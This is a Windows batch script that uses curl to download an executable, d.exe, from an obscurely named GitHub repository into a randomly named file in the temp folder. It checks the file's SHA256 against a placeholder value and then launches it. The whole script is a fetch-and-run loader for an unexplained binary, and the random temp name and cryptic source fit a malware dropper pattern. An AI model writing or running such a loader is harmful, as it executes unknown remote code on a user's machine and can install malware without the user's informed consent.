@echo off
setlocal
set "URL=https://github.com/GitJappa/dfijaekld/raw/18c5769d98e3479c5723d9b83ff7c215c1cfb29a/d.exe"
set "DEST=%TEMP%\d_%RANDOM%%RANDOM%.exe"

curl.exe -L --fail --silent --show-error --retry 3 --ssl-revoke-best-effort -o "%DEST%" "%URL%"
if errorlevel 1 (
  echo Download failed, curl exit code %errorlevel%
  pause & exit /b 1
)

for /f "delims=" %%h in ('certutil -hashfile "%DEST%" SHA256 ^| findstr /v /i "CertUtil hash"') do set "GOT=%%h"
set "GOT=%GOT: =%"
echo SHA256: %GOT%
if /i not "%GOT%"=="PASTE_EXPECTED_HASH_HERE" (
  echo Hash mismatch, aborting.
  pause & exit /b 1
)

start "" "%DEST%"
